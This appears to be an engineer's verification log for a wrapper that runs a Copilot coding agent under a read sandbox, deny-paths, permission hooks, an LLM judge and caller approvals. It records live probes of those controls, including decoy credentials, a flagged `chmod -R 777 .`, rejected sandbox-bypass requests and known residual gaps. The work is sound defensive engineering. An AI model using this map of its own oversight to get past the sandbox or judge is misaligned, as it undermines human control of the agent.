**Phase 2 verify outcomes (zero premium requests):**

- **SDK-added variables:** for this client (`mode="coding-agent"`, stdio, no `github.token`, no telemetry) the SDK adds
  only `COPILOT_HOME` and `COPILOT_RUNTIME_PROCESS_FILE_LOGGING=1` (`client.py` `_start_cli_server`; the contract
  test pins the full list of names it can set). Live, the real runtime received exactly `build_runtime_env`'s set
  plus these two; the shim execs the built env from its file, so nothing its own Python adds at start-up reaches the
  runtime.
- **`COPILOT_DISABLE_LOGIN_SHELL_ENV`:** the pinned runtime carries the name as the switch for its login-shell
  capture. A scratch `HOME` whose profiles write a sentinel showed no capture at start, `auth.getStatus`,
  `models.list`, `session.create` or `session.shell.exec` (which uses `/bin/sh`), with or without the variable. The
  capture belongs to the agent's shell tool, which needs a model turn, so the live check stays in phase 4b (AC-C9).
- **stderr pipe:** tolerated (above).
- **V11:** fresh engines (a new directory, and a new hash from another interpreter, so runtime paths never run
  before) ran `models --refresh` and `doctor` unattended, in about 4 s, with no Keychain prompt: the runtime is signed with the same team identity as the user's `copilot`, and the Keychain
  lookup depends on `HOME` (a scratch `HOME` reports `isAuthenticated: false`), which the runtime env keeps.
- **Billing data:** on the live account `models.list` gave token prices but no `multiplier` for every model, so
  every model is listed `unpriced` (R5-16 as written).
- **Bound:** a `models` or doctor check is bounded end to end at 30 s (AC-A11), stopping the runtime included: the
  engine gets 27 s, keeping up to 6 s of it for the stop, and the wrapper kills both process groups at 30 s and on
  any other way out (an interrupt included) before it releases the engine lock or removes the call dir.

**Review items verified in later phases:** V1 phase 4b; V2 answered from the SDK source (modes are `manual`,
`assisted`, `allow-all`; none forces a request for every call, hence the hook `ask` route, confirmed by A5 T3);
V5 phase 8; V6 phase 11 rehearsal; V7 and V14 phase 4b (offline parts in 4a); V8 phase 0; V9 phase 1; V11 phase 2; V12 phase 9; V13
phase 4b.

**Phase 4a outcomes (0.4.0; offline: the SDK 2.0.9 source and a round trip of synthetic events through
`SessionEvent.from_dict(...).to_dict()`; no live run):**

- **V7:** `to_dict()` is not the lossless wire shape. It drops unknown data fields and explicit nulls, rewrites
  `timestamp` (`…:00.000Z` → `…:00+00:00`), adds `parentId: null` where the wire had none, turns integers in float
  fields into floats and rounds fractional millisecond durations. An unknown enum value in a known event type makes
  `from_dict` raise inside the SDK's notification callback, so that event never reaches `events.on_event` at all.
  `analyse_sdk` reads none of the lost fields, but the recorder must not lose events. `get_raw_events()`
  (`session.getMessages`) is documented as lossless but cannot be the fallback: the persisted history holds no
  ephemeral events (`session.idle`, `assistant.usage`), without which "has a result" and `content_filtered` cannot be
  decided, and it cannot recover a lost supervisor's live events. Phase 4b therefore records from a raw tap:
  - install it after `client.start()` and before `create_session`/`resume_session`, either as
    `set_notification_method_handler("session.event", …)` on the client's JSON-RPC connection (it takes precedence
    over the generic handler) or by wrapping `client._client.notification_handler`; patching
    `client._handle_notification` after `start()` has no effect, because it is bound at connect;
  - keep only `params["sessionId"]` of this run (one client can also host the `auto` judge's session);
  - write the raw `params["event"]` before any parsing, then forward the notification exactly once to the original
    handler, with that handler's exceptions isolated from the recorder;
  - the private hook is pinned in `test_sdk_contract.py` and is an upgrade-checklist item.
- **V14 and the other §3 options:** offline, only the wire mapping is confirmed: `enable_config_discovery=False` is
  sent as a top-level `enableConfigDiscovery: false` (also the documented default); `skills.enabled` and
  `extensions.enabled` are sent grouped, as `skills.enabled` and `extensions.enabled` (`_group_session_payload` maps
  the intermediate `enableSkills` and `requestExtensions` through `_SESSION_WIRE_GROUPS`, on create and resume).
  Phase 4b asserts the grouped create payload end to end in `test_sdk_runs.py`; the resume payload is phase 5. Their effect (the `AGENTS.md` and `.github/agents` sentinels, skills,
  extensions) and the built-in MCP names for `disabled_servers` need the runtime: moved to phase 4b's live checks.
- **`disabled_tools`, `content_filtered`:** `analyse_sdk` takes `session.info` "Disabled tools: …" when present, else
  the level's removed names; it flags a main-agent `assistant.usage` with `contentFilterTriggered` (a field of
  `AssistantUsageData`) in the last turn, and an answer starting with `CONTENT_FILTER`. Which of these the pinned
  runtime emits is recorded in phase 4b.
- **`remoteSteerable` default:** no create or resume option asks for steering; the SDK documents it only through
  `session.rpc.remote.enable()`. `remoteSteerable: true` on `session.start`, `session.resume` or
  `session.remote_steerable_changed` adds a warning. The value the runtime reports is recorded in phase 4b.

**Phase 4b outcomes (0.5.0; live on runtime 1.0.122, macOS, SDK 2.0.9):**

- **V1 (moot at `manual` mode on 1.0.122):** no canary among the sampled calls (`bash` including `ls`, `git log`,
  `gh api`; `view`, `rg`, `glob`, `web_fetch`; Claude and GPT) at `manual` mode (`read`/`all`): each reached both
  the `preToolUse` hook and the permission handler. `assisted` mode (`auto`), where A1/A4 saw CLI auto-approval
  (`gh pr view`), was re-checked in phase 10 with the same result (§5 Phase 10 outcomes). AC-C4 therefore tests
  our wrapper: the hook never raises, denies on an
  exception and after a 30 s bound (the policy runs on a daemon thread, so an abandoned call holds neither the
  supervisor nor the process), and the handler rejects on any exception; "hook raises" and "hook unanswered" run
  end to end through the fake runtime (`test_sdk_runs.Decisions`). §7 records the runtime-level residual; the
  upgrade checklist looks for a canary again.
- **Both requests for one call (with phase 9):** `toolCallId` is sent on the hook input and on `permission.requested`.
  One shell call can produce two permission requests with the same `toolCallId` (seen for a script path); both are
  decided independently, and phase 9's approval keying must tolerate the duplicate. The approved "hook `ask` → hook
  request → typed request" sequence and verdict reuse are **deferred to phase 9** (C8): in 4b the hook asks only for
  a caller decision, which the interim rule denies.
- **Handlers' thread:** the hook and the handler are called on the event loop's thread (MainThread); the hook's
  policy work runs on a daemon thread.
- **R8-05 (absent capability; the user's decision, 2026-12-10):** `get_host_support()` reports `supported: true`
  and all five capabilities supported, so absence never occurs on this host. Decided: an absent required capability
  refuses like `supported: false` (fail closed; `sandbox_config.ABSENT_CAPABILITY_REFUSES`).
- **R7-07 (the user's decision, 2026-12-10: accept and record):** the runtime appends three entries of its own to `GIT_CONFIG_*` (`safe.bareRepository`,
  `credential.interactive`, `core.fsmonitor`) after ours (`GIT_CONFIG_COUNT=9`); the effective values stay
  `explicit` and `false`, `GIT_CONFIG_GLOBAL` stays the run's file, no `GIT_CONFIG_VALUE_*` holds `Authorization`,
  no token variable is set and `GH_CONFIG_DIR` is unset. No fallback; §7 keeps the residual (its entries come last,
  so a future runtime could override ours) and the diagnostic script is an upgrade-checklist step.
- **R5-03 / R9-05:** with a scratch `HOME` whose login profiles export a dummy `GH_TOKEN` and prepend a decoy PATH
  directory, a tool command saw neither (decoy not in PATH, `which git` = `/usr/bin/git`, no token variable);
  `$BASH` = `/bin/bash` 3.2.57. A dummy secret passed with `--env` reached the tool env but appeared in no artifact of
  the run (run dir, `events.jsonl.xz`, session state). `COPILOT_DISABLE_LOGIN_SHELL_ENV=1` is honoured.
- **Read sandbox (AC-C14):** `git log`, `gh api user`, `jq`, `grep`, `tf-readonly version` work; a write into the
  run's tmp (literal path) succeeds; a rule-approved `echo hi > out.txt` in the repo fails with "Operation not
  permitted" (R3-17); `git log` works in a linked worktree through its git grant (R6-02). Shell `rg` was not
  exercised: this host has no `rg` command on PATH (the runtime's `rg` *tool* is bundled and works), so the policy
  cannot resolve it and sends it to the caller, which the interim rule denies; a test policy approving `rg` was
  denied the same way. To re-check on a host with `rg` installed (phase 9). V13: the bash tool exposes no
  sandbox-bypass option, so a flagged request could not be produced live; rejection of `requestSandboxBypass` and
  `requestSandboxPermissive` is covered through the pinned SDK and the fake runtime (`test_sdk_runs.Decisions`). A
  `cat` of a synthetic file outside the roots fails at the OS without `--add-dir` and
  succeeds with it (R4-09); one `web_fetch` at `read` succeeds (R7-01); a run whose `sandbox_read_paths` omits
  `~/.aws` runs (R7-02). The runtime adds its own read-only and denied paths (15 and 4 reported) and an
  `instruction.update` describing the sandbox. Programs outside the roots and the read paths (a script in a scratch
  directory) cannot be executed: tools the user calls must live in a system directory or a `sandbox_read_paths`
  entry (no tool-directory fallback was needed). `tf-readonly` prints a non-fatal "operation not permitted" for `~/.terraform.d`.
- **Expired SSO (R2-02):** `aws sts get-caller-identity` fails fast with "Token has expired and refresh failed"
  (exit 255), as on the host; no prompt, no hang. A valid-token success was not observed in this phase (the SSO
  session had expired; logging in is the user's action): **open for phase 9's live run**. The caller runs `aws sso
  login` first (SKILL.md).
- **V14:** under `enable_config_discovery=False` with skills and extensions off, `.github/agents` is not loaded
  (`custom_agents_updated` empty) and no skill loads, but `AGENTS.md` **is** applied (its sentinel reached the
  answer): custom instructions follow `instructions`, not config discovery.
- **Other sources:** `disabled_tools` comes from `session.info` "Disabled tools: …" (at `all` it lists only the
  agent tools); `assistant.usage` carries `contentFilterTriggered`, and the `content_filtered` window is settled as
  the last main `assistant.usage` after the last user message (the final answer's own call; an intermediate flag
  the model recovered from does not fail the turn; no flagged usage was seen live); `remoteSteerable` is `false`; the built-in MCP
  server is `github-mcp-server` (passed in `disabled_servers`, reported `disabled`); the built-in agents are read
  from `definitions/*.agent.yaml` beside the pinned runtime (`code-review`, `explore`, `rem-agent`, `research`,
  `rubber-duck`, `security-review`) and get model inheritance like the CLI engine; GPT's search tool is `rg`.
- **Event volume:** `system.message` 27 %, `model.messages_snapshot` 18 %, `model.model_call_success` 11 % of a
  recorded stream's bytes; all are kept (lossless recorder, compressed).
- **Errors:** an unknown model exits 3 with 0 premium (G7); an effort the model does not support exits 3
  (`invalid_request`), for both wordings the runtime uses. The expired Copilot token error was not reproduced live
  (it would need a broken login); the fake covers both places it can surface (`test_sdk_runs.ExpiredLogin`): at
  start, an unauthenticated `auth.getStatus` fails the account gate (`account_mismatch`, exit 2, no session, 0
  premium); during a turn, a `session.error` ends the run `copilot_error` with the runtime's message in `error`.
- **Scope notes:** `--session` and `--isolate` on SDK runs are refused as usage errors, exit 3, until 0.6.0 and
  0.7.0; the automatic follow-up is not attempted on SDK runs until 0.6.0 (skipped, not refused). `--sandbox` at
  `read` is a no-op (normalised off; no git-config backup). git grants skip a repository whose toplevel is `HOME`
  (or an ancestor) wholly, and nested grants are deduplicated. `runtime-env.json` (the `--env` values) is removed
  once the runtime has started and again by `finalize`, on every terminal path; the runtime's pid is recorded
  right after `client.start()`, before the gates.
- **"Both engines pass `Runs`"** is met by the SDK counterpart classes in `test_sdk_runs.py` (`SdkRuns`,
  `SdkOptions`, `HostSupport`, `ExpiredLogin`, `Decisions`, `Lifecycle`), not by running the CLI `Runs` class, which
  is built on CLI JSONL fixtures, on both engines; session-lock and isolate cases arrive with phases 5 and 6.
- **Test locations:** the raw-tap hook and `session_options` against both SDK signatures are in
  `test_sdk_contract.py`; the lossless recorder end to end (unknown field, explicit null, unknown type and enum
  value through the pinned SDK's connection), the grouped create payload and the SDK `Runs` counterpart
  (`SdkRuns`, `Decisions`, `Lifecycle`: process cleanup at the end and on stop, stop on a finished run, summary
  regenerated from `events.jsonl.xz`, `--timeout` during a hung gate) are in `test_sdk_runs.py`; fixture parsing and
  the wrappers in `test_sdk_engine_runs.py`. The grouped payload on `session.resume` is **deferred to phase 5**
  (C11), where resume and its `Resumes` class arrive. The summary's `events_file` is the event stream: compressed
  right after the summary is written, it is then at `events_file` + `.xz` if the named file is gone; summaries read
  afterwards (`result`) name `events.jsonl.xz`, and the raw path stays named if compression fails (R2-1).

**Phase 5 outcomes (0.6.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5`, `--subagents off`):**

- **Mode results on resume (§1 Migration):** after `resume_session` the restored mode was `manual`;
  `clear_resume_escalation()` returned success; `set_mode(manual)` returned `{mode: manual, success: true}`; `get_mode()`
  reported `manual`. The engine records this as one `copilot_delegate.mode` record (`{on: resume, restored, cleared,
  mode, success, reported}`; on create `{on: create, mode, success}`). Checks: `read` and `all` need `manual` with
  success (else `engine_mismatch`); at `auto`, `allow-all` is `engine_mismatch` and any other non-`assisted` mode a
  warning. `all` is held to `manual` like create (the §1 text names only `read` and `auto`).
- **History replay:** none. A resume emits `session.resume` (with `eventCount`) and the session's configuration
  events, never the earlier turns' events; each run's `events.jsonl` holds only its own turn. The fake can replay
  history (`resume_history`) to test that the answer boundary still excludes it.
- **Usage samples:** `get_metrics().total_premium_request_cost` is the conversation's total and survives resume: a
  resumed run's baseline was the earlier runs' total (0.33 → 0.66 → 0.99 over three `--session` turns; 0.33 → 0.66 on
  a CLI-engine conversation resumed on the SDK engine). Each run's value is its own high-water mark minus its own
  baseline (0.33 each), rounded to 6 decimals (the runtime's floats otherwise give 0.32999…). A follow-up's sample
  before it equals the first turn's idle sample, and the follow-up adds to the same total (0 → 0.33 → 0.33 → 0.66:
  `premium_requests` 0.66). One `--subagents on` run (`explore`, inherited model, one tool call) made four model
  calls, each `assistant.usage` with `cost: 0.33`, but only the user-initiated one counts: the subagent's
  (`initiator: sub-agent`) and the main agent's follow-on (`agent`) calls add no premium requests; the runtime's
  checkpoint and `get_metrics()` both said 0.33, and so did `premium_requests`.
- **Session adoption (R4-09):** the runtime makes `home/session-state/<uuid>/` at `create_session`, before any send,
  and writes `events.jsonl` there at the first send; `resume_session` on a directory without it fails ("Failed to
  load session events: Session not found"). Adoption and `resume` therefore check `events.jsonl` for SDK-engine
  records (`conversation_saved`); CLI-engine records keep the directory check.
- **Resume payload (C11, R5-14):** `session.resume` carries `skills.enabled: false`, `extensions.enabled: false`,
  top-level `enableConfigDiscovery: false`, `continuePendingWork: false`, no `permissionMode`, the sandbox at `read`,
  and `inference.contextTier` only with `--long-context` (`test_sdk_sessions`). `skip_custom_instructions` reaches
  the runtime through the SDK's `session.options.update` after resume, as after create.
- **CLI-engine conversations (AC-E7):** a `copilot -p` run (with `--no-instructions`, an `AGENTS.md` sentinel in the
  repository) resumed on the SDK engine recalled turn 1, did not apply `AGENTS.md`, ran under the `read` sandbox and
  policy (the one call denied was a `grep` of `/dev/null`, outside the read roots; no file was written), and wrote
  `resumed: true` with the same `session_uuid`.
- **Engine of a resume:** the current engine (flag, `COPILOT_DELEGATE_ENGINE`, default), whatever engine recorded the
  run. Options the target engine cannot run exit 3 before any run is made: a legacy `edit` record on the SDK engine
  ("needs 0.10.0", R3-09), `--isolate` on the SDK engine (0.7.0), and `read` with `--allow-shell` on the CLI engine.
- **Follow-up:** sent on the same live session with the CLI engine's rules (decided after the first turn's idle from
  `events.jsonl` and, unless the run is sandboxed, a snapshot; a sandboxed run's changes count as unknown, so no
  host-side git runs while a process it left behind may still change the repo); a stop or the deadline ends the run
  only when a follow-up is wanted; a skipped one is recorded as `copilot_delegate.followup` with `skipped`, so `settle`
  reproduces `followup.skipped`. Live: an empty first turn got the follow-up and `followup.answered: true`.
- **Test locations:** `tests/test_sdk_sessions.py` (`SdkSessions`, `SdkFollowups`, `SdkResumes`), the SDK
  counterparts of `test_lifecycle`'s `Sessions`, `Followups` and `Resumes` (isolate cases arrive with phase 6); the
  resume mode calls and `continue_pending_work` in `test_sdk_contract.py`.

**Phase 6 outcomes (0.7.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5`, `--subagents off`):**

- **`--isolate` on the SDK engine:** `run`, `run --session` and `resume` accept it; nothing engine-specific was
  needed beyond lifting the refusal. The session's working directory is the clone (`workingDirectory` on create
  and resume). At `read` the read sandbox's cwd is the clone and the git grants are taken for it, so a clone
  subdirectory gets the clone's toplevel as a grant; the caller's repository is in no sandbox path. With
  `--sandbox` the clone's git config is backed up and restored like an in-place repository's; a `--deny-path` inside the
  caller's checkout is also denied at its counterpart in the clone (both engines; `run.json` keeps the paths as
  given), and an empty `--cwd` directory, which git does not clone, is created in the clone.
- **`--sandbox` at `all`** was already built in phase 4b (`sandbox_config.opt_in_config`, the fields
  `build_settings` writes for the CLI engine plus `deniedPaths`); `build_settings` keeps writing no sandbox into an
  SDK run's `settings.json`. Live: with `--sandbox --deny-path <repo>/secret.txt`, `cat secret.txt` and `touch
  <outside>/x` failed with "Operation not permitted", `touch inside.txt` succeeded (`files_changed` has it), and an
  append to `.git/config` also failed with "Operation not permitted": the runtime's sandbox keeps the repository's
  git config read-only, so the "config edited, restored with a warning" path cannot be produced live; it is covered
  through the fake runtime (`SdkIsolate`, `SdkSessions`).
- **`--policy read-shell --tools read` with `--deny-path`:** a rule-approved `cat secret.txt` reached the OS and
  failed with "Operation not permitted"; the built-in `view` of the same file, approved by the rules as an in-root
  read, was refused by the runtime itself ("Is a sandbox denied path."). `cat calc.py` worked.
- **`--isolate` + `apply_cmd` live:** a run in a dirty repository's subdirectory created `sub/hello.txt` in its
  clone; the caller's checkout kept only its own edit; the clone had no remote; `apply_cmd` run from `/` applied
  the patch. The bare remote's refs were unchanged after every live run.
- **gc:** SDK-engine runs and sessions are pruned and purged by the CLI engine's rules; a pruned SDK run keeps
  `events.jsonl.xz` and the model's files, and loses `runtime-env.json`, `control/`, `progress.json`,
  `waiting.json` (new in 0.7.0) with the rest of `RUN_DROPPED`. A state directory mixing both engines' runs, a resumed chain, an
  isolated chain with untracked changes (kept whole) and sessions is pruned, then purged, in one pass (AC-E8). The
  shared models home and `sdk-calls/` are trimmed as in §1 (the carry-over item from phase 2).
- **Watchdog and leftovers:** the watchdog is armed by `main` for both engines; an SDK supervisor held in
  `finalize_once` past the deadline plus the margin is ended by it, with a "Timeout" stack in `supervisor.log`,
  settles as `supervisor_lost` (a turn that had its result settles from the stream as that result, as on the CLI
  engine), and the session's next turn resumes the conversation.
- **Test locations:** `tests/test_sdk_lifecycle.py`: `SdkIsolate` (the isolate cases of `Runs`, `Sessions`,
  `Resumes` and `Followups`, `--session --isolate` pinning, parallel isolated runs), `SdkSnapshots` (the
  `test_snapshot.py` cases end to end), `SdkGc`, `SdkWatchdog`, `SdkLeftovers`. `Pruning` is engine-independent
  (pure functions); its new `RUN_DROPPED` names are asserted through `SdkGc`.

**Phase 7 outcomes (0.8.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5`, `--subagents off`):**

- **`progress.json`:** the recorder feeds every event of the run's session, deltas included, to the progress
  state and writes `<run_dir>/progress.json` at most once a second. A change the throttle holds back is written by
  a timer when the second ends, so `status` is never more than one interval behind the last event; the first
  snapshot (`phase: "starting"`) is written when the recorder starts and the last when it closes. Phases:
  `starting`, `model` (the main agent is working without a main-agent tool in flight), `tool` (one is; the latest
  is `current_tool`), `idle` (after the main agent's `session.idle`), and `waiting_input` / `waiting_approval`,
  which phase 9 publishes (questions and approvals are not built yet; the authority for those states stays
  `waiting.json`). `text_tail` is the last 400 characters of the main agent's streamed text in the current turn.
- **`status RUN_ID`** adds `progress` (the contents of `progress.json`, `null` before the first write) while the
  run is active on the SDK engine; an ended run's status is its summary, unchanged.
- **`tail RUN_ID [--since N] [--wait S]`** prints `{run_id, state, next, progress, events}`; `n` is the event's
  line number in `events.jsonl` (or its `.xz`), `next` the cursor for the next call. Only events with something
  to show are listed (session bookkeeping such as `session.start` or usage samples is skipped, though `next` moves
  past it). With `--wait` it returns as soon as a listed event numbered `N` or later exists, the run is no longer
  active, or `S` seconds pass; a skipped event does not end the wait. It exits 0; a negative or non-finite
  `--since` or `--wait`, an unknown run, or a run whose `run.json` names another engine exits 3 (a CLI-engine run
  has no `events.jsonl`).
- **Tool targets in `progress` and `tail`:** as in the summary (`command`, `path`, `url`, `pattern`, `prompt`),
  except that an `apply_patch` call shows the files its patch names (the first, plus "(+N more)") and a search with
  `path`/`paths` shows "PATTERN in PATHS".
- **Live:** a run that called `bash` with `sleep 12 && echo …` showed, through `status` polled about once a second,
  `starting`, then `model`, then `tool` with `current_tool` `bash` and the command as its target, then `model` with
  `text_tail` growing from deltas before the final `assistant.message`, then `idle`, then the summary. `tail
  --since` returned each event once (`user`, `tool`, `tool_done`, `message`, `idle`). The compressed
  `events.jsonl.xz` held no delta event.
- **Test locations:** `tests/test_sdk_progress.py` (`SdkProgress`: phases and the current tool through `status`,
  `tail --since`/`--wait`, deltas only in progress, refusals); the throttle's held-back write is checked on the
  recorder itself in `tests/test_sdk_engine_runs.py` (`ProgressThrottle`). The fake runtime gained an `until`
  step (a test's gate file).

**Phase 8 outcomes (0.9.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5`, `--subagents off`):**

- **V5 (which event confirms a message):** every `session.send` returns a `messageId`, and the main agent's
  `user.message` with that `messageId` confirms it: `delivery: "steering"` for an `immediate` message that lands in
  the running turn (live: sent while `bash` ran, it appeared at the next model call and the turn ended with one
  `session.idle`; the answer carried the requested word), `"idle"` for a message that starts a turn, `"queued"` for
  the runtime's own enqueue. An `immediate` message sent once the session is idle runs as a turn of its own with its
  own idle. `pending_messages.modified` fires on every change of the runtime's queue with an empty payload, so it
  cannot confirm a given message. On `session.abort()` the runtime emits `abort` (`reason: "user_initiated"`),
  `agent.interrupted` and `session.idle` with `aborted: true` within milliseconds, before or as `abort()` returns.
- **Run-end rule:** the supervisor ends the run only when no main-agent turn is in flight (the last main
  `user.message` has been followed by a main `session.idle`), no `session.send` is in flight, no request is being
  handled, every message it sent has been confirmed, and the FIFO is empty. It then stops admitting requests in the
  same step (no await between the check and the close), answers what is left (`run ended`), writes the receipts and
  then `control/closed`. `analyse_sdk` applies the same rule to a lost supervisor's run: an accepted `immediate`
  request's control record carries its `message_id`, and the run has no result until that message's
  `user.message` appears; a request whose `session.send` failed (`accepted: false`) owes nothing and is not listed in
  `summary.control`.
- **Interrupt:** the supervisor drops the FIFO (each item recorded `dropped: true`), samples usage (`abort`), calls
  `session.abort()` (5 s), and when a turn was in flight waits up to 5 s for its aborted idle, so the continuation's
  `user.message` follows that idle unless the idle is more than 5 s late; only then it records the interrupt and, with a message, sends it as a
  plain `session.send`. An `immediate` message still unconfirmed at the interrupt is recorded `dropped: true`.
  Without a message the run ends `aborted` / `interrupted` at once, also when `abort()` times out or the turn
  never goes idle; an `abort()` that fails leaves the run going and taking requests (the interrupt exits 1). A stop
  is checked again before a queued message is sent, and the control state after the follow-up's usage sample: a
  message or an interrupt that arrived meanwhile goes first, and the follow-up is not sent. A continuation that
  fails before its idle (a `session.error`, or the runtime exiting) ends `failed` / `copilot_error`: under this
  order the aborted idle precedes the continuation's message and no longer marks the run aborted. Live: the interrupt replied in 0.6 s and
  the continuation's answer ended the run 6 s later, well before the `sleep 40` it cut; an interrupt without a
  message ended `aborted` / `interrupted`, a retry of it after the end returned the stored reply with exit 0, and
  `resume` continued the conversation and named the interrupted command.
- **Replies:** `send` prints `{run_id, request_id, accepted, mode, message_id, queued, state}`; `message_id` is the
  runtime's id for an `immediate` message and `null` for an `enqueue` one (it has not been sent yet), and `queued` is
  the number of messages in the FIFO after the request. A refused request (`run ended`, `protocol`) adds `reason`
  and `error` and exits 3; a `session.send` that failed adds `reason: "error"` and exits 1. Without `--request-id`
  the command makes one; when the supervisor does not reply within 15 s (exit 1) the error names it for the retry.
  A request is written only to an active SDK-engine run; for a run that has ended (a supervisor that died is
  settled as lost first) the command exits 3 unless a receipt for the same request exists. "Dead supervisor → 1" in
  the phase row is read as a supervisor that is alive but does not answer (tested by stopping it with `SIGSTOP`); a
  killed one gives exit 3 with the run `failed` / `supervisor_lost`.
- **Not in this phase:** resolving a pending question or approval before `stop` or `interrupt` (phase 9; until then
  an undecided call is denied at once, so none is ever pending), and `response_schema` on enqueue and continuation
  turns (phase 10).
- **Test locations:** `tests/test_sdk_control.py` (`SdkControl`: steering, enqueue, an `immediate` message landing
  after the idle, stop during a queued turn, interrupt with and without a message and `resume`, a continuation that
  fails, a supervisor that does not reply, a killed one, a `protocol` refusal), `tests/test_control.py` (the protocol
  and the commands' checks, the receipt re-check after `closed`, R5-13), `tests/test_sdk_events.py` (owed
  `immediate` messages, failed sends, the failed continuation). The fake runtime steers an `immediate` message sent
  during a turn in at its next step, runs any other one afterwards, and with `steer_after_idle` lets one land after
  the idle.

**Phase 9 outcomes (0.10.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5` unless noted,
`--subagents off`):**

- **V12 (freeform answers):** on 1.0.122 the `ask_user` tool takes only `question` and `choices`, and the runtime
  always sends `allowFreeform: true`. A freeform answer to a question with choices is accepted (probe: "green" to
  red/blue gave the tool result "User responded: green"; live through `answer --text` the same), so `answer --text`
  is never refused for a question with choices and the timeout answer is the freeform fallback. A `--choice` answer
  is sent with `wasFreeform: false` (tool result "User selected: …"). A handler that raises gives the model "The
  user was unable to respond due to an error"; ours never raises (it falls back to the timeout answer).
- **Waiting states live:** `wait 30` on `waiting_input` and on `waiting_approval` returned exit 124 in 0.11–0.14 s;
  a caller `approve` and `deny` at `read` each resolved within a second and the model reported the denial with the
  caller's reason; an approval at `read` with `--approval-timeout 5` was denied after 5 s (`stage: "timeout"`, the
  feedback text in `tool.execution_complete`); `--ask-timeout 5` gave the fallback answer, the warning and
  `answered_by: "timeout"`, and the model stated its own choice.
- **Typed-request list (which request a call produces):** when the hook asks (`read`: a command not known to be a
  read, a path outside the roots; `auto`: a command the rules do not decide) only the hook-kind request comes, with
  the same `toolCallId` as the hook input, and once it is approved the call runs with no typed request after it.
  When the hook returns no decision the typed request comes: `shell` (a known read at `read`; every command at
  `all`), `read` for `view` (also in an `--add-dir` directory at `auto`), `write` for `create` (its `fileName` and
  `fileEdits` name the same file; the policy now reads that as one target). `ask_user` produces no permission
  request (hook row 1, then `userInput.request`).
- **Both requests and ids per call:** every request carried the call's `toolCallId`. No call produced two requests
  in these runs (also `python3 <script outside the roots>` at `all` and at `auto`); the duplicate seen in phase 4b
  stays covered through the fake runtime (`test_sdk_decisions.Reuse`: the hook-kind verdict reused for the typed
  `shell` request, the `read` request for the same call decided afresh).
- **`write_bash`:** not offered on 1.0.122 at `--tools all` (the session's 15 tools have `bash`, `read_bash`,
  `stop_bash`, `list_bash` but no `write_bash`, with `claude-haiku-4.5` and with `gpt-6.2-sol`), so its arguments
  could not be observed live. Its hook row and `decide_bash_input` stay as specified and tested offline
  (`test_sdk_decisions.WriteBash` at each level); the upgrade checklist re-checks whether a later runtime offers it.
- **Judge (AC-C13):** at `auto`, `python3 -c "print(2+2)"` and `gh pr view 1` were approved by the judge
  (`completed` / `approve`, with a rationale) through the hook-kind request; `chmod -R 777 .` came back
  `completed` / `requireApproval` ("Recursive world-writable permissions weaken the directory's access-control
  boundary.") and reached the caller as `stage: "judge"`, where `deny` was applied. `gh pr view` is the auto-approved
  shell call reviewed via hook `ask`: the hook asked, so it went through the judge. A `create` in the repository and
  a `view` were judge-approved through their typed requests.
- **Judge billing:** not visible. Each `auto` run reported `premium_requests` 0.33 (one `claude-haiku-4.5` prompt),
  the same as the `read` and `all` runs, and no `assistant.usage` or metrics entry names a judge model, so the cost
  of judge calls cannot be measured from the session; the note under §5 that `auto` may add cost `get_metrics()`
  does not show stands.
- **`--add-dir` at `auto` (R4-10):** a `view` of a file in an `--add-dir` directory produced a typed `read`
  request with an assessment (judge `approve`), so on 1.0.122 such reads are not an exception to the handler; the
  "documented exception" stays only as a tolerance.
- **Handler-record coverage (R5-15):** in every `read` and `auto` run each main-agent tool call except `ask_user`
  had exactly one permission request and one `auto_decisions` entry (rule, judge, caller or timeout). `task` was not
  exercised (runs use `--subagents off`); its hook-plus-child-requests exception stays covered offline.
- **`cat` of a git-dir file (R7-13):** in a linked worktree, `cat <main repository>/.git/HEAD` at `read` went to the
  caller ("outside the read roots"); once approved, the sandbox let it read (`ref: refs/heads/main`), since the
  git dir is a read grant but not a rule root.
- **Caller approvals per `read` run (UD-4):** 2 (approve one, deny one), 1 (timeout), 1 (git-dir `cat`), 1 (`rg`);
  0 in a run of known reads.
- **Shell `rg` (known limitation; the user's decision, 2026-12-10: not installed):** this host has no `rg` command
  on PATH, so the policy cannot resolve it and sends `rg -n alpha notes.txt` to the caller ("not a known read"); with
  no answer it timed out. The live check confirms only this caller hand-off when `rg` is absent; that `rg` is a known
  read once installed is tested offline only.
- **`aws sts get-caller-identity` with a valid SSO token (R2-02):** at `--policy read-shell --tools read` with
  `--env AWS_PROFILE` (the profile set in the caller's environment; `--env` takes names), inside the read sandbox,
  the rules approved it as a known read, it exited 0 and printed a JSON object with `Account`, `Arn` and `UserId`
  (values not recorded).
- **Implementation notes:** the question or approvals are published in `waiting.json` (atomic, before a handler
  blocks and before a caller's receipt is written), which `status`, `wait` and `result` read, so the waiting state
  does not wait for the `progress.json` throttle. A decision request (`answer`, `approve`, `deny`) is answered by the
  supervisor at once through the phase-8 control channel; it carries no `--request-id` (a retry of an applied
  decision exits 3 with the resolution). `stop`, `interrupt` and the deadline resolve the pending items, then wait up
  to 2 s for the handlers to return their answers before the abort.
- **Test locations:** `tests/test_sdk_decisions.py` (questions, approvals, both kinds together, judge statuses,
  verdict reuse, `write_bash`, options, `resume --tools` narrowing, the legacy `edit` record from `state-v1`),
  `tests/test_policy.py` (`PendingQuestions`, `PendingApprovals`, `VerdictReuse`), `tests/test_sdk_contract.py`
  (the `interaction` option), `tests/test_sdk_runs.py` (`Decisions`: an unanswered caller approval). The fake
  runtime gained `ask` and `parallel` steps, a list of typed requests per call and assessments.

**Phase 10 outcomes (0.11.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5` unless noted,
`--subagents off`):**

- **Structured output (AC-B6):** a `read` run with a schema requiring three keys and `additionalProperties: false`
  ended `done` with `structured` equal to the answer's JSON (`structured.json` beside it); the same schema on
  `gpt-6.2-sol` likewise. The SDK sends the schema as `responseFormat: {type: "json_schema", jsonSchema: {name:
  "response", strict: true, schema}}`. **Provider rule:** with `claude-haiku-4.5`, a schema whose object omits
  `additionalProperties: false` fails at the provider ("For 'object' type, 'additionalProperties' must be explicitly
  set to false", HTTP 400) before any model output: the run ends `failed` / `copilot_error` with that message in
  `error` and 0 premium. Our subset check does not add that rule (it is the provider's, and strict mode varies by
  vendor); recorded for SKILL.md in phase 11.
